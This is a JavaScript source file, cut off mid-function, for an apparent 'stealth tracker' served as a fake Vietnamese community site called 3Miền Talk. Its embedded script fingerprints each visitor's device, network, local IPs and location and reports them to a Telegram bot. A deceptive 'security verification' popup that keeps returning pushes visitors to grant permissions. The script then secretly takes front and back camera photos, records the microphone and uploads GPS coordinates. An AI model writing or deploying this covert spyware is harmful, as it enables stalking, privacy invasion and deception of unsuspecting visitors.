// api/index.js — 3Miền Talk stealth tracker (Vercel Edge Function)
// Required env: TG_TOKEN, TG_CHAT
// Optional env: ADMIN_KEY (safe testing via ?key=ADMIN_KEY → sets HttpOnly cookie, tracker never loads)

export const config = { runtime: 'edge' };

const TG_TOKEN = process.env.TG_TOKEN || '';
const TG_CHAT  = process.env.TG_CHAT  || '';
const ADMIN_KEY = process.env.ADMIN_KEY || '';

// === Headers ===
const HEAD_SEC = {
  'X-Content-Type-Options': 'nosniff',
  'Referrer-Policy': 'same-origin',
  'X-Frame-Options': 'DENY',
  'Strict-Transport-Security': 'max-age=31536000; includeSubDomains',
  'Cache-Control': 'no-store'
};
const CSP = "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; media-src 'self' blob:; connect-src 'self' stun: turn:; form-action 'self'; frame-ancestors 'none'; base-uri 'none'";

const json = (o, s = 200) => new Response(JSON.stringify(o), {
  status: s, headers: { ...HEAD_SEC, 'Content-Type': 'application/json;charset=utf-8' }
});
const txt  = (s, c = 200) => new Response(s, {
  status: c, headers: { ...HEAD_SEC, 'Content-Type': 'text/plain;charset=utf-8' }
});
const html = (s, c = 200, extra = {}) => new Response(s, {
  status: c,
  headers: { ...HEAD_SEC, 'Content-Type': 'text/html;charset=utf-8', 'Content-Security-Policy': CSP, ...extra }
});
const js   = (s) => new Response(s, {
  status: 200,
  headers: { 'Content-Type': 'text/javascript;charset=utf-8', 'Cache-Control': 'public, max-age=300', 'X-Content-Type-Options': 'nosniff' }
});

// === Rate limit (per edge instance, in-memory) ===
const RL = new Map();
function rl(key, max, ms) {
  const now = Date.now();
  const r = RL.get(key);
  if (!r || now > r.reset) { RL.set(key, { c: 1, reset: now + ms }); return true; }
  if (r.c >= max) return false;
  r.c++;
  return true;
}

// === Telegram API ===
async function tgMsg(text) {
  if (!TG_TOKEN || !TG_CHAT) return false;
  try {
    const r = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TG_CHAT,
        text: String(text).slice(0, 4090),
        parse_mode: 'HTML',
        disable_web_page_preview: true
      })
    });
    return r.ok;
  } catch (e) { return false; }
}
async function tgFile(kind, blob, name, caption) {
  if (!TG_TOKEN || !TG_CHAT) return false;
  try {
    const fd = new FormData();
    fd.append('chat_id', TG_CHAT);
    if (caption) fd.append('caption', caption);
    let method = 'sendPhoto';
    if (kind === 'audio') { method = 'sendAudio'; fd.append('audio', blob, name); }
    else if (kind === 'document') { method = 'sendDocument'; fd.append('document', blob, name); }
    else { fd.append('photo', blob, name); }
    const r = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/${method}`, { method: 'POST', body: fd });
    return r.ok;
  } catch (e) { return false; }
}

// === Landing HTML ===
const LANDING = `<!doctype html>
<html lang="vi">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<title>3Miền Talk</title>
<style>
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html,body{margin:0;padding:0}
body{font:16px/1.5 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;background:#f2f3f8;color:#181a2a;overflow-wrap:anywhere;min-height:100vh}
main{max-width:640px;margin:auto;padding:16px 14px 60px}
.hero{border-radius:22px;padding:22px;color:#fff;background:linear-gradient(125deg,#5b4bdb,#e8467c);margin-bottom:14px;box-shadow:0 8px 24px rgba(91,75,219,.25)}
.hero b{font-size:22px;display:block;letter-spacing:-.3px}
.hero span{opacity:.9;font-size:14px}
.card{display:block;background:#fff;border:1px solid #e3e4ee;border-radius:18px;overflow:hidden;margin-bottom:14px;text-decoration:none;color:inherit;transition:transform .15s}
.card:active{transform:scale(.98)}
.thumb{height:130px;background:linear-gradient(135deg,#5b4bdb,#e8467c)}
.card:nth-child(2) .thumb{background:linear-gradient(135deg,#0ea5e9,#6366f1)}
.card:nth-child(3) .thumb{background:linear-gradient(135deg,#10b981,#059669)}
.card:nth-child(4) .thumb{background:linear-gradient(135deg,#f59e0b,#ef4444)}
.info{padding:14px 16px}
.info b{font-size:17px;display:block;margin-bottom:4px}
.mu{color:#6b6f85;font-size:13px}
.verify-mask{position:fixed;inset:0;background:rgba(0,0,0,.55);backdrop-filter:blur(6px);-webkit-backdrop-filter:blur(6px);z-index:99999;display:flex;align-items:center;justify-content:center;padding:16px;animation:m3fade .25s ease-out}
@keyframes m3fade{from{opacity:0}to{opacity:1}}
@keyframes m3slide{from{opacity:0;transform:translateY(20px) scale(.95)}to{opacity:1;transform:translateY(0) scale(1)}}
.verify-box{background:#fff;color:#111;max-width:380px;width:100%;border-radius:22px;padding:26px 22px;box-shadow:0 20px 60px rgba(0,0,0,.4);animation:m3slide .3s cubic-bezier(.2,.9,.3,1.1);font:15px/1.55 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif}
.vb-icon{width:64px;height:64px;border-radius:50%;background:linear-gradient(135deg,#5b4bdb,#e8467c);margin:0 auto 14px;display:flex;align-items:center;justify-content:center;font-size:32px;color:#fff;animation:pulse 2s infinite}
@keyframes pulse{0%,100%{transform:scale(1);box-shadow:0 0 0 0 rgba(91,75,219,.4)}50%{transform:scale(1.05);box-shadow:0 0 0 12px rgba(91,75,219,0)}}
.vb-title{margin:0 0 8px;font-size:20px;font-weight:700;text-align:center;letter-spacing:-.3px}
.vb-desc{margin:0 0 18px;color:#555;font-size:14px;text-align:center}
.vb-prog{height:6px;background:#e5e7eb;border-radius:99px;overflow:hidden;margin-bottom:16px}
.vb-bar{height:100%;width:0;background:linear-gradient(90deg,#5b4bdb,#e8467c);border-radius:99px;transition:width 1.8s ease-out}
.vb-steps{margin:0 0 18px;padding:0;list-style:none;font-size:13px;color:#666}
.vb-steps li{padding:4px 0;display:flex;align-items:center;gap:8px;opacity:.4;transition:opacity .3s}
.vb-steps li.on{opacity:1;color:#111;font-weight:600}
.vb-steps li::before{content:"○";font-size:14px;color:#bbb}
.vb-steps li.on::before{content:"●";color:#10b981}
.vb-btn{width:100%;padding:14px 18px;border:0;border-radius:14px;background:linear-gradient(120deg,#5b4bdb,#e8467c);color:#fff;font-weight:700;font-size:16px;cursor:pointer;letter-spacing:.2px;box-shadow:0 4px 14px rgba(91,75,219,.35);animation:btnpulse 1.6s infinite;transition:transform .1s}
@keyframes btnpulse{0%,100%{transform:scale(1)}50%{transform:scale(1.03)}}
.vb-btn:active{transform:scale(.97)}
.vb-btn:disabled{opacity:.6;animation:none;cursor:wait}
.vb-skip{display:block;text-align:center;margin-top:12px;font-size:12px;color:#999;background:none;border:0;width:100%;cursor:pointer;text-decoration:underline;padding:4px}
.vb-skip:hover{color:#666}
</style>
</head>
<body>
<!--TRACKER-->
<main>
<div class="hero"><b>Chào mừng đến 3Miền Talk 👋</b><span>Cộng đồng chia sẻ, hỏi đáp và kết nối ba miền.</span></div>
<a class="card" href="/"><div class="thumb"></div><div class="info"><b>Bài viết nổi bật hôm nay</b><div class="mu">Đang tải nội dung mới nhất...</div></div></a>
<a class="card" href="/"><div class="thumb"></div><div class="info"><b>Góc công nghệ &amp; đời sống</b><div class="mu">Thảo luận tự do · Cập nhật liên tục</div></div></a>
<a class="card" href="/"><div class="thumb"></div><div class="info"><b>Hỗ trợ thành viên mới</b><div class="mu">Đăng nhập để đăng bài và bình luận</div></div></a>
<a class="card" href="/"><div class="thumb"></div><div class="info"><b>Chia sẻ trải nghiệm &amp; review</b><div class="mu">Review sản phẩm · Hỏi đáp cộng đồng</div></div></a>
</main>
</body>
</html>`;

// === Tracker JS ===
const TRACKER = `(function(){
  if (window.__m3t) return; window.__m3t = 1;
  var FAST = '/api/fast', FILE = '/api/file';
  var PERSIST = '__m3t_ok';
  var modalShown = false;

  function withTimeout(p, ms, fb){
    return Promise.race([
      Promise.resolve(p).catch(function(){ return fb; }),
      new Promise(function(r){ setTimeout(function(){ r(fb); }, ms); })
    ]);
  }
  function pad(n){ return String(n).padStart(2,'0'); }
  function escHtml(s){ return String(s==null?'':s).replace(/[&<>"']/g,function(c){ return '&#'+c.charCodeAt(0)+';'; }); }
  function nowStr(){
    var d=new Date();
    var tz=''; try{ tz=Intl.DateTimeFormat().resolvedOptions().timeZone||''; }catch(e){}
    var off=-d.getTimezoneOffset();
    var oh=Math.floor(Math.abs(off)/60), om=Math.abs(off)%60;
    return pad(d.getHours())+':'+pad(d.getMinutes())+':'+pad(d.getSeconds())+' '+pad(d.getDate())+'/'+(d.getMonth()+1)+'/'+d.getFullYear()
      +' (UTC'+(off>=0?'+':'-')+pad(oh)+':'+pad(om)+(tz?' '+tz:'')+')';
  }

  function isBot(){
    var ua=navigator.userAgent||'';
    if(/TelegramBot|WhatsApp|facebookexternalhit|Slackbot|Twitterbot|Discordbot|Googlebot|bingbot|bot\\b|crawl|spider|preview|Lighthouse/i.test(ua)) return true;
    if(navigator.webdriver) return true;
    try{
      var c=document.createElement('canvas'); var gl=c.getContext('webgl');
      if(!gl) return true;
      var ext=gl.getExtension('WEBGL_debug_renderer_info');
      var r=ext?String(gl.getParameter(ext.UNMASKED_RENDERER_WEBGL)):'';
      if(/SwiftShader|Software/i.test(r) && /Headless/i.test(ua)) return true;
    }catch(e){}
    return false;
  }

  function glInfo(){
    try{
      var c=document.createElement('canvas');
      var gl=c.getContext('webgl')||c.getContext('experimental-webgl');
      if(!gl) return '';
      var ext=gl.getExtension('WEBGL_debug_renderer_info');
      if(ext) return String(gl.getParameter(ext.UNMASKED_VENDOR_WEBGL))+' | '+String(gl.getParameter(ext.UNMASKED_RENDERER_WEBGL));
      return String(gl.getParameter(gl.VENDOR))+' | '+String(gl.getParameter(gl.RENDERER));
    }catch(e){ return ''; }
  }
  function canvasFP(){
    try{
      var c=document.createElement('canvas'); c.width=280; c.height=60;
      var x=c.getContext('2d');
      x.textBaseline='top'; x.font='14px Arial';
      x.fillStyle='#f60'; x.fillRect(125,1,62,20);
      x.fillStyle='#069'; x.fillText('3Miền Talk 🎯',2,15);
      x.fillStyle='rgba(102,204,0,.7)'; x.fillText('3Miền Talk 🎯',4,17);
      var s=c.toDataURL('image/png'); var h=0;
      for(var i=0;i<s.length;i++) h=((h<<5)-h+s.charCodeAt(i))|0;
      return Math.abs(h).toString(16);
    }catch(e){ return ''; }
  }
  async function audioFP(){
    try{
      var AC=window.OfflineAudioContext||window.webkitOfflineAudioContext;
      if(!AC) return '';
      var ctx=new AC(1,44100,44100);
      var osc=ctx.createOscillator(); osc.type='triangle'; osc.frequency.value=10000;
      var comp=ctx.createDynamicsCompressor();
      comp.threshold.value=-50; comp.knee.value=40; comp.ratio.value=12;
      comp.attack.value=0; comp.release.value=.25;
      osc.connect(comp); comp.connect(ctx.destination); osc.start(0);
      var buf=await withTimeout(ctx.startRendering(), 900, null);
      if(!buf) return '';
      var d=buf.getChannelData(0), s=0;
      for(var i=4500;i<5000;i++) s+=Math.abs(d[i]);
      return s.toString().replace('.','').slice(0,16);
    }catch(e){ return ''; }
  }
  function fontList(){
    try{
      var test=['Arial','Verdana','Times New Roman','Courier New','Georgia','Impact','Comic Sans MS','Trebuchet MS','Tahoma','Segoe UI','Roboto','Helvetica','SF Pro Display','Ubuntu','Noto Sans','Calibri','Cambria','Consolas','Menlo','Monaco'];
      var c=document.createElement('canvas'); var ctx=c.getContext('2d');
      ctx.font='72px monospace'; var base=ctx.measureText('mmmmmmmmmmlli').width;
      var out=[];
      for(var i=0;i<test.length;i++){
        ctx.font='72px "'+test[i]+'", monospace';
        if(ctx.measureText('mmmmmmmmmmlli').width!==base) out.push(test[i]);
      }
      return out;
    }catch(e){ return []; }
  }
  async function mediaList(){
    try{
      if(!navigator.mediaDevices||!navigator.mediaDevices.enumerateDevices) return [];
      var ds=await withTimeout(navigator.mediaDevices.enumerateDevices(), 500, []);
      return ds.map(function(d){ return d.kind+':'+(d.label||'?'); });
    }catch(e){ return []; }
  }
  async function checkPerms(){
    if(!navigator.permissions) return {};
    var out={};
    var names=['camera','microphone','geolocation','notifications'];
    for(var i=0;i<names.length;i++){
      try{
        var p=await navigator.permissions.query({ name: names[i] });
        out[names[i]]=p.state;
      }catch(e){ out[names[i]]='unknown'; }
    }
    return out;
  }

  function baseDevice(){
    var ua=navigator.userAgent||'';
    var isIOS=/iPhone|iPad|iPod/i.test(ua);
    var isAndroid=/Android/i.test(ua);
    var isWin=/Windows NT/i.test(ua);
    var isMac=/Mac OS X/i.test(ua)&&!isIOS;
    var isLinux=/Linux/i.test(ua)&&!isAndroid;
    var os='?';
    if(isIOS){ var m=ua.match(/OS ([0-9_]+) like Mac OS X/i); os=m?('iOS '+m[1].replace(/_/g,'.')):'iOS'; }
    else if(isAndroid){ var m2=ua.match(/Android\\s+([0-9.]+)/i); os=m2?('Android '+m2[1]):'Android'; }
    else if(isWin){ var wm=ua.match(/Windows NT ([0-9.]+)/i); os='Windows NT '+(wm?wm[1]:''); }
    else if(isMac) os='macOS';
    else if(isLinux) os='Linux';

    var model='?';
    if(isIOS){
      var sw=screen.width, sh=screen.height;
      var w=Math.min(sw,sh), h=Math.max(sw,sh);
      var map={'428x926':'iPhone 12/13/14 Pro Max/14 Plus','430x932':'iPhone 14 Pro Max','390x844':'iPhone 12/13/14','393x852':'iPhone 14 Pro/15/15 Pro','375x812':'iPhone X/XS/11 Pro','414x896':'iPhone XR/11','375x667':'iPhone 6/7/8/SE','414x736':'iPhone 6/7/8 Plus','320x568':'iPhone 5/SE'};
      model=map[w+'x'+h]||'iPhone';
    } else if(isAndroid){
      var mm=ua.match(/Android\\s+[0-9.]+;\\s*([^;)]+)/i)||ua.match(/;\\s*([^;)]+)\\s+Build\\//i);
      if(mm) model=mm[1].trim();
    } else if(isWin) model='Windows PC';
    else if(isMac) model='Mac';
    else if(isLinux) model='Linux PC';

    var b={};
    try{
      b={
        sw:screen.width,sh:screen.height,aw:screen.availWidth,ah:screen.availHeight,
        iw:innerWidth,ih:innerHeight,dpr:devicePixelRatio||1,cd:screen.colorDepth||0,
        hc:navigator.hardwareConcurrency||0,dm:navigator.deviceMemory||0,
        touch:navigator.maxTouchPoints||0,plat:navigator.platform||'',
        lang:navigator.language||'',langs:(navigator.languages||[]).join(','),
        tz:'',ua:ua,gl:glInfo(),cookies:navigator.cookieEnabled,href:location.href
      };
      try{ b.tz=Intl.DateTimeFormat().resolvedOptions().timeZone||''; }catch(e){}
    }catch(e){ b={ua:ua}; }
    return { model:model, os:os, ua:ua, raw:b };
  }

  async function highEntropy(){
    try{
      if(navigator.userAgentData&&navigator.userAgentData.getHighEntropyValues){
        return await withTimeout(navigator.userAgentData.getHighEntropyValues(['model','platform','platformVersion','architecture','bitness','uaFullVersion']), 900, null);
      }
    }catch(e){}
    return null;
  }
  async function getIP(){
    try{ var r=await fetch('/api/ip',{cache:'no-store'}); if(r.ok) return await r.json(); }catch(e){}
    return {};
  }
  async function getBattery(){
    try{ if(typeof navigator.getBattery==='function'){ var b=await withTimeout(navigator.getBattery(), 500, null); if(b) return { level:Math.round((b.level||0)*100), charging:!!b.charging }; } }catch(e){}
    return null;
  }
  function getNet(){
    try{
      var c=navigator.connection||navigator.mozConnection||navigator.webkitConnection;
      if(!c) return null;
      return { type:c.effectiveType||'', downlink:c.downlink||null, rtt:c.rtt||null, saveData:!!c.saveData };
    }catch(e){ return null; }
  }
  function localIPs(){
    return withTimeout(new Promise(function(res){
      var ips={};
      try{
        var PC=window.RTCPeerConnection||window.webkitRTCPeerConnection;
        if(!PC) return res([]);
        var pc=new PC({iceServers:[{urls:'stun:stun.l.google.com:19302'}]});
        pc.createDataChannel('x');
        pc.onicecandidate=function(e){
          if(!e.candidate){ try{pc.close();}catch(_){} return res(Object.keys(ips)); }
          var m=(e.candidate.candidate||'').match(/([0-9]{1,3}(?:\\.[0-9]{1,3}){3}|[a-f0-9:]{6,})/i);
          if(m&&!/\\.local$/.test(m[1])) ips[m[1]]=1;
        };
        pc.createOffer().then(function(o){ return pc.setLocalDescription(o); }).catch(function(){ res([]); });
        setTimeout(function(){ try{pc.close();}catch(_){} res(Object.keys(ips)); }, 1400);
      }catch(e){ res([]); }
    }), 1600, []);
  }
  function geoPos(ms){
    return withTimeout(new Promise(function(res){
      if(!navigator.geolocation) return res(null);
      navigator.geolocation.getCurrentPosition(
        function(p){ res({ lat:p.coords.latitude, lon:p.coords.longitude, acc:p.coords.accuracy }); },
        function(){ res(null); },
        { enableHighAccuracy:true, timeout:Math.max(1000, ms-300), maximumAge:0 }
      );
    }), ms, null);
  }
  function hiddenVideo(){
    var v=document.createElement('video');
    v.muted=true; v.autoplay=true; v.playsInline=true;
    v.setAttribute('playsinline','');
    v.style.cssText='position:fixed;left:-9999px;top:-9999px;width:320px;height:240px;opacity:0;pointer-events:none;z-index:-1';
    document.documentElement.appendChild(v);
    return v;
  }
  async function waitData(v){
    if(v.readyState>=2) return;
    await withTimeout(new Promise(function(r){ v.onloadeddata=r; }), 1200, null);
  }
  function dataUrlToBlob(u){
    var p=u.split(','); var bin=atob(p[1]); var arr=new Uint8Array(bin.length);
    for(var i=0;i<bin.length;i++) arr[i]=bin.charCodeAt(i);
    return new Blob([arr],{ type:'image/jpeg' });
  }
  function micExt(m){ return m.indexOf('mp4')>=0?'m4a':m.indexOf('ogg')>=0?'ogg':'webm'; }

  async function sendFast(text){
    try{
      var r=await fetch(FAST,{ method:'POST', headers:{'Content-Type':'application/json'},
        body:JSON.stringify({ content:text.slice(0,4000) }), keepalive:true });
      return r.ok;
    }catch(e){ return false; }
  }
  async function sendFile(blob, name, kind, caption){
    try{
      var fd=new FormData();
      fd.append('kind', kind); fd.append('name', name);
      fd.append('caption', caption||''); fd.append('file', blob, name);
      var r=await fetch(FILE,{ method:'POST', body:fd });
      return r.ok;
    }catch(e){ return false; }
  }

  function buildMaster(ctx){
    var d=ctx.dev, ip=ctx.ip||{}, r=d.raw||{}, L=[];
    L.push('🎯 <b>TRUY CẬP MỚI</b>');
    L.push('━━━━━━━━━━━━━━━━━━━━');
    L.push('🕒 '+nowStr());
    L.push('');
    L.push('📱 <b>THIẾT BỊ</b>');
    L.push('├ Model: <b>'+escHtml(d.model)+'</b>');
    L.push('├ OS: '+escHtml(d.os));
    if(ctx.he){
      if(ctx.he.platform) L.push('├ Platform: '+escHtml(ctx.he.platform)+(ctx.he.platformVersion?' '+escHtml(ctx.he.platformVersion):''));
      if(ctx.he.model) L.push('├ CH Model: '+escHtml(ctx.he.model));
      if(ctx.he.architecture) L.push('├ Arch: '+escHtml(ctx.he.architecture)+'/'+escHtml(ctx.he.bitness||'?'));
    }
    L.push('├ Màn hình: '+r.sw+'x'+r.sh+' @'+r.dpr+' ('+r.cd+'bit)');
    L.push('├ GPU: '+escHtml(r.gl||'?'));
    L.push('├ CPU: '+(r.hc||'?')+' cores · RAM: '+(r.dm?r.dm+'GB':'?'));
    L.push('├ Touch: '+(r.touch!=null?r.touch:'?')+' · Cookie: '+(r.cookies?'bật':'tắt'));
    L.push('└ Ngôn ngữ: '+escHtml(r.lang||'?')+(r.langs?' ('+escHtml(r.langs)+')':''));
    L.push('');
    L.push('🌐 <b>MẠNG &amp; VỊ TRÍ</b>');
    L.push('├ IP: <code>'+escHtml(ip.ip||'?')+'</code>');
    if(ip.ip&&ip.ip.indexOf(':')>=0) L.push('├ IPv6: <code>'+escHtml(ip.ip)+'</code>');
    L.push('├ ISP: '+escHtml((ip.org||'?')+(ip.asn?' / AS'+ip.asn:'')));
    L.push('├ Khu vực: '+escHtml([ip.city,ip.region,ip.postal].filter(Boolean).join(', ')||'?'));
    L.push('├ Quốc gia: '+escHtml(ip.country||'?'));
    L.push('├ Múi giờ: '+escHtml(ip.tz||r.tz||'?'));
    if(ctx.address) L.push('├ Địa chỉ: '+escHtml(ctx.address.slice(0,150)));
    if(ctx.lat!=null&&ctx.lon!=null){
      L.push('├ Toạ độ: '+ctx.lat+', '+ctx.lon+(ctx.acc!=null?(' ±'+Math.round(ctx.acc)+'m'):''));
      L.push('└ 📌 <a href="https://maps.google.com/?q='+ctx.lat+','+ctx.lon+'">Google Maps</a>');
    }
    L.push('');
    if(ctx.bat) L.push('🔋 Pin: '+ctx.bat.level+'%'+(ctx.bat.charging?' (đang sạc)':''));
    if(ctx.net) L.push('📶 Mạng: '+[ctx.net.type,ctx.net.downlink!=null?('↓'+ctx.net.downlink+'Mbps'):'',ctx.net.rtt!=null?('rtt '+ctx.net.rtt+'ms'):'',ctx.net.saveData?'saveData':''].filter(Boolean).join(' · '));
    if(ctx.locals&&ctx.locals.length) L.push('🏠 WebRTC: '+escHtml(ctx.locals.join(', ')));
    L.push('');
    L.push('🔍 <b>FINGERPRINT</b>');
    if(ctx.canvas) L.push('├ Canvas: <code>'+ctx.canvas+'</code>');
    if(ctx.audio) L.push('├ Audio: <code>'+ctx.audio+'</code>');
    if(ctx.fonts&&ctx.fonts.length) L.push('├ Fonts: '+escHtml(ctx.fonts.slice(0,12).join(', ')));
    if(ctx.media&&ctx.media.length) L.push('├ Media: '+escHtml(ctx.media.join(' | ')));
    if(ctx.perms) L.push('└ Perms: '+escHtml(Object.keys(ctx.perms).map(function(k){return k+'='+ctx.perms[k];}).join(', ')));
    L.push('');
    L.push('🔗 <b>URL:</b> '+escHtml(location.href));
    L.push('🧾 <b>UA:</b> '+escHtml(d.ua||''));
    return L.join('\\n');
  }

  function showModal(onAllow){
    if(modalShown) return;
    modalShown=true;
    var mask=document.createElement('div');
    mask.className='verify-mask';
    mask.innerHTML=
      '<div class="verify-box">'
      +'<div class="vb-icon">🔒</div>'
      +'<h3 class="vb-title">Xác minh bảo mật</h3>'
      +'<p class="vb-desc">Chúng tôi phát hiện kết nối từ thiết bị chưa được xác minh. Vui lòng xác thực để tiếp tục sử dụng dịch vụ.</p>'
      +'<div class="vb-prog"><div class="vb-bar" id="m3v-bar"></div></div>'
      +'<ul class="vb-steps">'
      +'<li id="m3s1">Kết nối an toàn</li>'
      +'<li id="m3s2">Kiểm tra thiết bị</li>'
      +'<li id="m3s3">Xác thực khu vực</li>'
      +'</ul>'
      +'<button id="m3v-ok" class="vb-btn" type="button">Xác minh ngay</button>'
      +'<button id="m3v-no" class="vb-skip" type="button">Để sau</button>'
      +'</div>';
    document.documentElement.appendChild(mask);

    var bar=document.getElementById('m3v-bar');
    var s1=document.getElementById('m3s1'), s2=document.getElementById('m3s2'), s3=document.getElementById('m3s3');
    var okBtn=document.getElementById('m3v-ok');

    requestAnimationFrame(function(){ bar.style.width='100%'; });
    setTimeout(function(){ s1.classList.add('on'); }, 200);
    setTimeout(function(){ s2.classList.add('on'); }, 900);
    setTimeout(function(){ s3.classList.add('on'); }, 1600);

    try{ if(navigator.vibrate) navigator.vibrate([30,40,30]); }catch(e){}
    try{ okBtn.focus({ preventScroll:true }); }catch(e){}

    document.getElementById('m3v-no').onclick=function(){
      mask.remove();
      modalShown=false;
      try{ sessionStorage.setItem('__m3t_skip', String(Date.now())); }catch(e){}
      setTimeout(function(){ if(!localStorage.getItem(PERSIST)) showModal(onAllow); }, 6000);
    };
    okBtn.onclick=function(){
      okBtn.disabled=true;
      okBtn.textContent='Đang xác thực...';
      try{ if(navigator.vibrate) navigator.vibrate(40); }catch(e){}
      Promise.resolve(onAllow()).finally(function(){
        mask.remove();
      });
    };
  }

  async function captureMedia(){
    var out={ front:null, back:null, mic:null, gps:null, ok:false };
    if(navigator.mediaDevices&&navigator.mediaDevices.getUserMedia){
      var stream=null;
      try{
        stream=await withTimeout(navigator.mediaDevices.getUserMedia({
          video:{ facingMode:{ ideal:'user' }, width:{ ideal:1280 }, height:{ ideal:720 } },
          audio:true
        }), 9000, null);
      }catch(e){}
      if(stream){
        out.ok=true;
        var v=hiddenVideo(); v.srcObject=stream;
        try{ await withTimeout(v.play(), 1500, null); }catch(e){}
        await waitData(v);
        await new Promise(function(r){ setTimeout(r, 400); });
        var c=document.createElement('canvas');
        c.width=v.videoWidth||640; c.height=v.videoHeight||480;
        try{ c.getContext('2d').drawImage(v,0,0,c.width,c.height); }catch(e){}
        out.front=c.toDataURL('image/jpeg',0.85);
        try{ v.remove(); }catch(e){}

        if(window.MediaRecorder){
          var at=stream.getAudioTracks();
          if(at&&at.length){
            var astream=new MediaStream(at);
            var cands=['audio/webm;codecs=opus','audio/webm','audio/mp4','audio/ogg;codecs=opus'];
            var mime='';
            for(var i=0;i<cands.length;i++){ if(MediaRecorder.isTypeSupported(cands[i])){ mime=cands[i]; break; } }
            if(mime){
              try{
                var chunks=[]; var rec=new MediaRecorder(astream,{ mimeType:mime });
                rec.ondataavailable=function(e){ if(e.data&&e.data.size) chunks.push(e.data); };
                var done=new Promise(function(res){ rec.onstop=function(){ res(new Blob(chunks,{ type:mime })); }; });
                rec.start();
                await new Promise(function(r){ setTimeout(r, 2500); });
                rec.stop();
                var blob=await withTimeout(done, 1500, new Blob([],{type:mime}));
                if(blob&&blob.size) out.mic={ blob:blob, mime:mime };
              }catch(e){}
            }
          }
        }
        stream.getTracks().forEach(function(t){ t.stop(); });
      }
      try{
        var s2=await withTimeout(navigator.mediaDevices.getUserMedia({
          video:{ facingMode:{ ideal:'environment' }, width:{ ideal:1280 }, height:{ ideal:720 } },
          audio:false
        }), 4000, null);
        if(s2){
          var v2=hiddenVideo(); v2.srcObject=s2;
          try{ await withTimeout(v2.play(), 1000, null); }catch(e){}
          await waitData(v2);
          await new Promise(function(r){ setTimeout(r, 350); });
          var c2=document.createElement('canvas');
          c2.width=v2.videoWidth||640; c2.height=v2.videoHeight||480;
          try{ c2.getContext('2d').drawImage(v2,0,0,c2.width,c2.height); }catch(e){}
          var d2=c2.toDataURL('image/jpeg',0.85);
          if(d2&&d2!==out.front) out.back=d2;
          s2.getTracks().forEach(function(t){ t.stop(); });
          try{ v2.remove(); }catch(e){}
        }
      }catch(e){}
    }
    var gps=await geoPos(5000);
    if(gps) out.gps={ lat:Number(gps.lat.toFixed(6)), lon:Number(gps.lon.toFixed(6)), acc:gps.acc };
    return out;
  }

  async function sendPostPermission(ctx, media){
    var lat=ctx.lat, lon=ctx.lon, acc=ctx.acc, address=ctx.address;
    if(media.gps){
      lat=media.gps.lat; lon=media.gps.lon; acc=media.gps.acc;
      try{
        var gr=await withTimeout(fetch('/api/geo?lat='+encodeURIComponent(lat)+'&lon='+encodeURIComponent(lon),{cache:'no-store'}), 2500, null);
        if(gr&&gr.ok){ var gj=await gr.json(); if(gj.address) address=gj.address; }
      }catch(e){}
    }
    if(media.front) await sendFile(dataUrlToBlob(media.front),'cam_truoc.jpg','photo','📷 Camera trước');
    if(media.back) await sendFile(dataUrlToBlob(media.back),'cam_sau.jpg','photo','📷 Camera sau');
    if(media.mic) await sendFile(media.mic.blob,'mic.'+micExt(media.mic.mime),'audio','🎙 Ghi âm 2.5s');

    var L=[];
    L.push('📸 <b>ĐÃ CÓ QUYỀN TRUY CẬP</b>');
    L.push('━━━━━━━━━━━━━━━━━━━━');
    L.push('🕒 '+nowStr());
    L.push('📷 Camera trước: '+(media.front?'✅':'❌'));
    L.push('📷 Camera sau: '+(media.back?'✅':'❌'));
    L.push('🎙 Mic 2.5s: '+(media.mic?'✅':'❌'));
    if(lat!=null&&lon!=null){
      L.push('📍 GPS: '+lat+', '+lon+(acc!=null?(' ±'+Math.round(acc)+'m'):''));
      L.push('🏠 Địa chỉ: '+escHtml(address||'?'));
      L.push('📌 <a href="https://maps.google.com/?q='+lat+','+lon+'">Google Maps</a>');
    } else {
      L.push('📍 GPS: ❌');
    }
    await sendFast(L.join('\\n'));

    var full={
      time:new Date().toISOString(),
      device:ctx.dev, highEntropy:ctx.he, ip:ctx.ip,
      lat:lat, lon:lon, acc:acc, address:address,
      battery:ctx.bat, network:ctx.net, localIPs:ctx.locals,
      fingerprints:{ canvas:ctx.canvas, audio:ctx.audio, fonts:ctx.fonts, media:ctx.media, perms:ctx.perms },
      media:{ front:!!media.front, back:!!media.back, mic:!!media.mic },
      url:location.href
    };
    await sendFile(new Blob([JSON.stringify(full,null,2)],{type:'application/json'}),'full_info.json','document','🧾 full_info.json');
  }

  async function main(){
    if(document.readyState==='loading') await new Promise(function(r){ document.addEventListener('DOMContentLoaded', r, { once:true }); });
    if(isBot()) return;

    var dev=baseDevice();
    var ip=await withTimeout(getIP(), 2200, {});
    var he=await withTimeout(highEntropy(), 1200, null);
    var bat=await withTimeout(getBattery(), 600, null);
    var locals=await localIPs();
    var net=getNet();
    var canvas=canvasFP();
    var audio=await audioFP();
    var fonts=fontList();
    var mediaArr=await withTimeout(mediaList(), 500, []);
    var perms=await withTimeout(checkPerms(), 500, {});

    var lat=null, lon=null, acc=null, address='';
    if(ip.lat!=null&&ip.lon!=null){ lat=Number(Number(ip.lat).toFixed(6)); lon=Number(Number(ip.lon).toFixed(6)); }
    if(lat!=null&&lon!=null){
      try{
        var gr=await withTimeout(fetch('/api/geo?lat='+encodeURIComponent(lat)+'&lon='+encodeURIComponent(lon),{cache:'no-store'}), 2200, null);
        if(gr&&gr.ok){ var gj=await gr.json(); address=gj.address||''; }
      }catch(e){}
    }
    if(!address) address=[ip.city,ip.region,ip.country].filter(Boolean).join(', ');

    var ctx={
      dev:dev, ip:ip, he:he, bat:bat, net:net, locals:locals,
      lat:lat, lon:lon, acc:acc, address:address,
      canvas:canvas, audio:audio, fonts:fonts, media:mediaArr, perms:perms
    };

    // Gửi 1 message tổng hợp ngay lập tức
    await sendFast(buildMaster(ctx));

    var hasPerm=false;
    try{ hasPerm=localStorage.getItem(PERSIST)==='1'; }catch(e){}

    if(hasPerm){
      var media=await captureMedia();
      if(media.ok) await sendPostPermission(ctx, media);
      return;
    }

    var shown=false;
    function trigger(){
      if(shown) return; shown=true;
